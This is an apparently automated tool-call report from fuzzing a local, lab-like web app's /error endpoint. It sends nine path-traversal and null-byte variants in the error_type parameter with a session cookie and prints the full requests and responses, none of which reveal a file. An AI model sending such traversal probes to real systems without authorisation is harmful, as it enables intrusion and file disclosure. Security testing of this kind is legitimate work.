# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpOUMWO3bqDOs4tidtLFseCzyJ
- **Identifier**: traversal_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/
https: auto
keyword: root|flag|Internal Server
max-body-size: 4096
max-requests: 9
method: GET
query:
    error_message: test
    error_type: '{{params(t)}}'
redirect-times: 3
runtime_id: af64f71e-2a99-417c-a429-a52c3defc416
timeout: 10
url: http://127.0.0.1:32820/error
variables:
    t:
        - ../templates/not_implemented.html
        - ./not_implemented.html
        - js/../not_implemented.html
        - ..\not_implemented.html
        - not_implemented.html/
        - '%2e%2e%2ftemplates%2fnot_implemented.html'
        - not_implemented.html%00
        - templates/not_implemented.html
        - static/../not_implemented.html
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 2031,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "root|flag|Internal Server",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/error?error_message=test\u0026error_type=..%2Ftemplates%2Fnot_implemented.html",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /error?error_message=test\u0026error_type=..%2Ftemplates%2Fnot_implemented.html HTTP/1.1\r\nHost: 127.0.0.1:32820\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 332,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:07:39 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 2031\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eError\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"/static/css/style.css\"\u003e\n    \u003cstyle\u003e\n        .error-container {\n            margin-top: 50px;\n            text-align: center;\n        }\n        .error-message {\n            font-size: 24px;\n            color: red;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row justify-content-between mt-5\"\u003e\n            \u003cdiv class=\"col-md-9\"\u003e\n                \u003ch2\u003eError!\u003c/h2\u003e\n                \n                    \u003cdiv class=\"error-content\"\u003e\n                        \u003cdiv class=\"error-feature\"\u003e\n    \u003ch3\u003eFeature Not Implemented\u003c/h3\u003e\n    \u003cp\u003eAn error occurred.\u003c/p\u003e\n\u003c/div\u003e\n                    \u003c/div\u003e\n                \n                \u003ca href=\"/home\" class=\"btn btn-primary\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"col-md-3\"\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eNavigation\u003c/h5\u003e\n                        \u003cul class=\"list-group\"\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/home\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/profile\"\u003eProfile\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/error?error_type=not_implemented.html\u0026amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.\"\u003eLoan Request\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/loan_details\"\u003eLoan Details\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/logout\"\u003eExit\u003c/a\u003e\u003c/li\u003e\n                        \u003c/ul\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n    \u003c!-- Bootstrap Bundle with Popper --\u003e\n    \u003cscript src=\"/static/js/bootstrap.bundle.min.js\"\u003e\u003c/script\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-911545589.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:07:39 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 2031\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eError\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"/static/css/style.css\"\u003e\n    \u003cstyle\u003e\n        .error-container {\n            margin-top: 50px;\n            text-align: center;\n        }\n        .error-message {\n            font-size: 24px;\n            color: red;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row justify-content-between mt-5\"\u003e\n            \u003cdiv class=\"col-md-9\"\u003e\n                \u003ch2\u003eError!\u003c/h2\u003e\n                \n                    \u003cdiv class=\"error-content\"\u003e\n                        \u003cdiv class=\"error-feature\"\u003e\n    \u003ch3\u003eFeature Not Implemented\u003c/h3\u003e\n    \u003cp\u003eAn error occurred.\u003c/p\u003e\n\u003c/div\u003e\n                    \u003c/div\u003e\n                \n                \u003ca href=\"/home\" class=\"btn btn-primary\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"col-md-3\"\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eNavigation\u003c/h5\u003e\n                        \u003cul class=\"list-group\"\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/home\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/profile\"\u003eProfile\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/error?error_type=not_implemented.html\u0026amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.\"\u003eLoan Request\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/loan_details\"\u003eLoan Details\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/logout\"\u003eExit\u003c/a\u003e\u003c/li\u003e\n                        \u003c/ul\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n    \u003c!-- Bootstrap Bundle with Popper --\u003e\n    \u003cscript src=\"/static/js/bootstrap.bundle.min.js\"\u003e\u003c/script\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 2268,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32820/error?error_message=test\u0026error_type=..%2Ftemplates%2Fnot_implemented.html"
    },
    {
      "artifact_error": null,
      "body_size": 2031,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "root|flag|Internal Server",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/error?error_message=test\u0026error_type=.%2Fnot_implemented.html",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /error?error_message=test\u0026error_type=.%2Fnot_implemented.html HTTP/1.1\r\nHost: 127.0.0.1:32820\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 319,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:07:39 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 2031\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eError\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"/static/css/style.css\"\u003e\n    \u003cstyle\u003e\n        .error-container {\n            margin-top: 50px;\n            text-align: center;\n        }\n        .error-message {\n            font-size: 24px;\n            color: red;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row justify-content-between mt-5\"\u003e\n            \u003cdiv class=\"col-md-9\"\u003e\n                \u003ch2\u003eError!\u003c/h2\u003e\n                \n                    \u003cdiv class=\"error-content\"\u003e\n                        \u003cdiv class=\"error-feature\"\u003e\n    \u003ch3\u003eFeature Not Implemented\u003c/h3\u003e\n    \u003cp\u003eAn error occurred.\u003c/p\u003e\n\u003c/div\u003e\n                    \u003c/div\u003e\n                \n                \u003ca href=\"/home\" class=\"btn btn-primary\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"col-md-3\"\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eNavigation\u003c/h5\u003e\n                        \u003cul class=\"list-group\"\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/home\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/profile\"\u003eProfile\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/error?error_type=not_implemented.html\u0026amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.\"\u003eLoan Request\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/loan_details\"\u003eLoan Details\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/logout\"\u003eExit\u003c/a\u003e\u003c/li\u003e\n                        \u003c/ul\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n    \u003c!-- Bootstrap Bundle with Popper --\u003e\n    \u003cscript src=\"/static/js/bootstrap.bundle.min.js\"\u003e\u003c/script\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1266995599.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:07:39 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 2031\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eError\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"/static/css/style.css\"\u003e\n    \u003cstyle\u003e\n        .error-container {\n            margin-top: 50px;\n            text-align: center;\n        }\n        .error-message {\n            font-size: 24px;\n            color: red;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row justify-content-between mt-5\"\u003e\n            \u003cdiv class=\"col-md-9\"\u003e\n                \u003ch2\u003eError!\u003c/h2\u003e\n                \n                    \u003cdiv class=\"error-content\"\u003e\n                        \u003cdiv class=\"error-feature\"\u003e\n    \u003ch3\u003eFeature Not Implemented\u003c/h3\u003e\n    \u003cp\u003eAn error occurred.\u003c/p\u003e\n\u003c/div\u003e\n                    \u003c/div\u003e\n                \n                \u003ca href=\"/home\" class=\"btn btn-primary\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"col-md-3\"\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eNavigation\u003c/h5\u003e\n                        \u003cul class=\"list-group\"\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/home\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/profile\"\u003eProfile\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/error?error_type=not_implemented.html\u0026amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.\"\u003eLoan Request\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/loan_details\"\u003eLoan Details\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/logout\"\u003eExit\u003c/a\u003e\u003c/li\u003e\n                        \u003c/ul\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n    \u003c!-- Bootstrap Bundle with Popper --\u003e\n    \u003cscript src=\"/static/js/bootstrap.bundle.min.js\"\u003e\u003c/script\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 2268,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32820/error?error_message=test\u0026error_type=.%2Fnot_implemented.html"
    },
    {
      "artifact_error": null,
      "body_size": 2031,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "root|flag|Internal Server",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/error?error_message=test\u0026error_type=js%2F..%2Fnot_implemented.html",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /error?error_message=test\u0026error_type=js%2F..%2Fnot_implemented.html HTTP/1.1\r\nHost: 127.0.0.1:32820\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 325,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:07:39 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 2031\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eError\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"/static/css/style.css\"\u003e\n    \u003cstyle\u003e\n        .error-container {\n            margin-top: 50px;\n            text-align: center;\n        }\n        .error-message {\n            font-size: 24px;\n            color: red;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row justify-content-between mt-5\"\u003e\n            \u003cdiv class=\"col-md-9\"\u003e\n                \u003ch2\u003eError!\u003c/h2\u003e\n                \n                    \u003cdiv class=\"error-content\"\u003e\n                        \u003cdiv class=\"error-feature\"\u003e\n    \u003ch3\u003eFeature Not Implemented\u003c/h3\u003e\n    \u003cp\u003eAn error occurred.\u003c/p\u003e\n\u003c/div\u003e\n                    \u003c/div\u003e\n                \n                \u003ca href=\"/home\" class=\"btn btn-primary\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"col-md-3\"\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eNavigation\u003c/h5\u003e\n                        \u003cul class=\"list-group\"\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/home\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/profile\"\u003eProfile\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/error?error_type=not_implemented.html\u0026amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.\"\u003eLoan Request\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/loan_details\"\u003eLoan Details\u003c/a\u003e\u003c/li\u003e\n                            \u003cli class=\"list-group-item\"\u003e\u003ca href=\"/logout\"\u003eExit\u003c/a\u003e\u003c/li\u003e\n                        \u003c/ul\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n    \u003c!-- Bootstrap Bundle with Popper --\u003e\n    \u003cscript src=\"/static/js/bootstrap.bundle.min.js\"\u003e\u003c/script\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2038813180.txt",
      "response_preview": "HTTP/1.1 2

... [truncated 11165 tokens, 72758 bytes and 899 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

00,
      "transport_error": null,
      "url": "http://127.0.0.1:32820/error?error_message=test\u0026error_type=static%2F..%2Fnot_implemented.html"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3174200467.txt",
  "request_completed_count": 9,
  "request_count": 9,
  "request_sent_count": 9,
  "response_received_count": 9,
  "status_code_distribution": {
    "200": 5,
    "500": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 9 requests, concurrent=3 ===
[info] [3/9] http://127.0.0.1:32820/error?error_message=test&error_type=js%2F..%2Fnot_implemented.html -> status=200, body=2031 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/9] http://127.0.0.1:32820/error?error_message=test&error_type=.%2Fnot_implemented.html -> status=200, body=2031 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/9] http://127.0.0.1:32820/error?error_message=test&error_type=..%2Ftemplates%2Fnot_implemented.html -> status=200, body=2031 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/9] http://127.0.0.1:32820/error?error_message=test&error_type=..%5Cnot_implemented.html -> status=500, body=265 bytes, duration=16ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/9] http://127.0.0.1:32820/error?error_message=test&error_type=not_implemented.html%2F -> status=200, body=2031 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/9] http://127.0.0.1:32820/error?error_message=test&error_type=%252e%252e%252ftemplates%252fnot_implemented.html -> status=500, body=265 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/9] http://127.0.0.1:32820/error?error_message=test&error_type=not_implemented.html%2500 -> status=500, body=265 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/9] http://127.0.0.1:32820/error?error_message=test&error_type=static%2F..%2Fnot_implemented.html -> status=200, body=2031 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/9] http://127.0.0.1:32820/error?error_message=test&error_type=templates%2Fnot_implemented.html -> status=500, body=265 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3174200467.txt
[info] === Batch Request Summary ===
Total: 9, Sent: 9, Responses: 9, Filtered: 0, Transport errors: 0
Status distribution: map[200:5 500:4]

--- Request #1 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=..%2Ftemplates%2Fnot_implemented.html
Path: /error?error_message=test&error_type=..%2Ftemplates%2Fnot_implemented.html
HTTPS: false
Status: 200
Size: 2031 bytes
Duration: 25ms
request #1 packet (preview):
GET /error?error_message=test&error_type=..%2Ftemplates%2Fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-911545589.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2031

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        <div class="error-feature">
    <h3>Feature Not Implemented</h3>
    <p>An error occurred.</p>
</div>
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
Keyword Match: not found

--- Request #2 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=.%2Fnot_implemented.html
Path: /error?error_message=test&error_type=.%2Fnot_implemented.html
HTTPS: false
Status: 200
Size: 2031 bytes
Duration: 18ms
request #2 packet (preview):
GET /error?error_message=test&error_type=.%2Fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1266995599.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2031

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        <div class="error-feature">
    <h3>Feature Not Implemented</h3>
    <p>An error occurred.</p>
</div>
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
Keyword Match: not found

--- Request #3 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=js%2F..%2Fnot_implemented.html
Path: /error?error_message=test&error_type=js%2F..%2Fnot_implemented.html
HTTPS: false
Status: 200
Size: 2031 bytes
Duration: 15ms
request #3 packet (preview):
GET /error?error_message=test&error_type=js%2F..%2Fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2038813180.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2031

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        <div class="error-feature">
    <h3>Feature Not Implemented</h3>
    <p>An error occurred.</p>
</div>
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
